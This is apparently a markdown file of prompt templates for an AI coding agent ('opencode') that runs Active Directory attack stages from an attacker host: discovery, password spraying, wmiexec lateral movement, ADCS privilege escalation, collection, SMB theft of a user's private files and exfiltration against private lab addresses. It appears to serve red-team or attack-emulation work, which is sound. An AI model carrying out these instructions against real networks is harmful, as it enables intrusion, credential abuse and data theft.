# Attacker opencode prompt templates

English only. Run on the attacker host with the matching skill installed. Shared runtime lives in [ad-attack/SKILL.md](ad-attack/SKILL.md).

## ad-discovery

Category: Discovery.

```text
opencode run "Use the ad-discovery skill: execute discovery.orientation against domain."
```

## ad-credential

Category: Credential Access.

```text
opencode run "Use the ad-credential skill: using the usernames of wordlists, execute credential.password-spray against domain."
```

## ad-lateral

Category: Lateral Movement.

```text
opencode run "Use the ad-lateral skill: using the password of user alice, execute lateral.exec-wmiexec against host 172.16.24.11."
```

## ad-collection

Category: Information Theft - Collection.

```text
opencode run "Use the ad-collection skill: execute collection.archive against domain."
```

## ad-privesc

Category: Privilege Escalation.

```text
opencode run "Use the ad-privesc skill: using the password of user alice, execute privesc.adcs-find against domain."
```

## ad-steal

Category: Information Theft - File Theft.

```text
opencode run "Use the ad-steal skill: using the password of user hr, execute steal.smb against host 172.16.24.21 path C:\Users\hr\Desktop\role_private_files."
```

## ad-exfil

Category: Information Theft - Exfiltration.

```text
opencode run "Use the ad-exfil skill: using the password of user alice, execute exfil.smb against host 172.16.24.11."
```
